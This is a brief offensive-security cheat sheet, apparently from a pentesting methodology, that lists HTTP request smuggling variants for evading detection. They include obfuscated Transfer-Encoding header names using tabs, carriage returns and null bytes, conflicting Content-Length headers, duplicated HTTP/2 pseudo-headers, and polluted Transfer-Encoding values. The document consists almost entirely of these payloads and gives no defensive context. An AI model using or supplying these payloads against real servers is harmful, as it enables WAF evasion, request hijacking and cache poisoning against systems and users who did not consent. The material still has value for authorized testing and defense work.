# Methodologies: Detection Bypass Techniques (Advanced)

**Header Name Obfuscation:**

```http
Transfer-Encoding : chunked          # Space before colon
Transfer-Encoding\t: chunked         # Tab
Transfer\rEncoding: chunked          # Carriage return
Transfer\x00Encoding: chunked        # Null byte (rare)
Transfer\x0bEncoding: chunked        # Vertical tab
```

**Multiple Content-Length Variations:**

```http
Content-Length: 10
Content-Length: 20
Content-length: 30           # Case variation
CONTENT-LENGTH: 40           # Uppercase
Content-Length : 50          # Space before colon
```

**HTTP/2 Pseudo-Header Smuggling:**

```http
:method: POST
:path: /
:authority: target.com
:method: GET                  # Duplicate pseudo-header
content-length: 0
content-length: 50            # Duplicate content-length
```

**Transfer-Encoding Value Pollution:**

```http
Transfer-Encoding: chunked, identity
Transfer-Encoding: identity, chunked
Transfer-Encoding: chunked;q=1
Transfer-Encoding: chunked\x20\x20
Transfer-Encoding: chunked\x0d\x0a
```
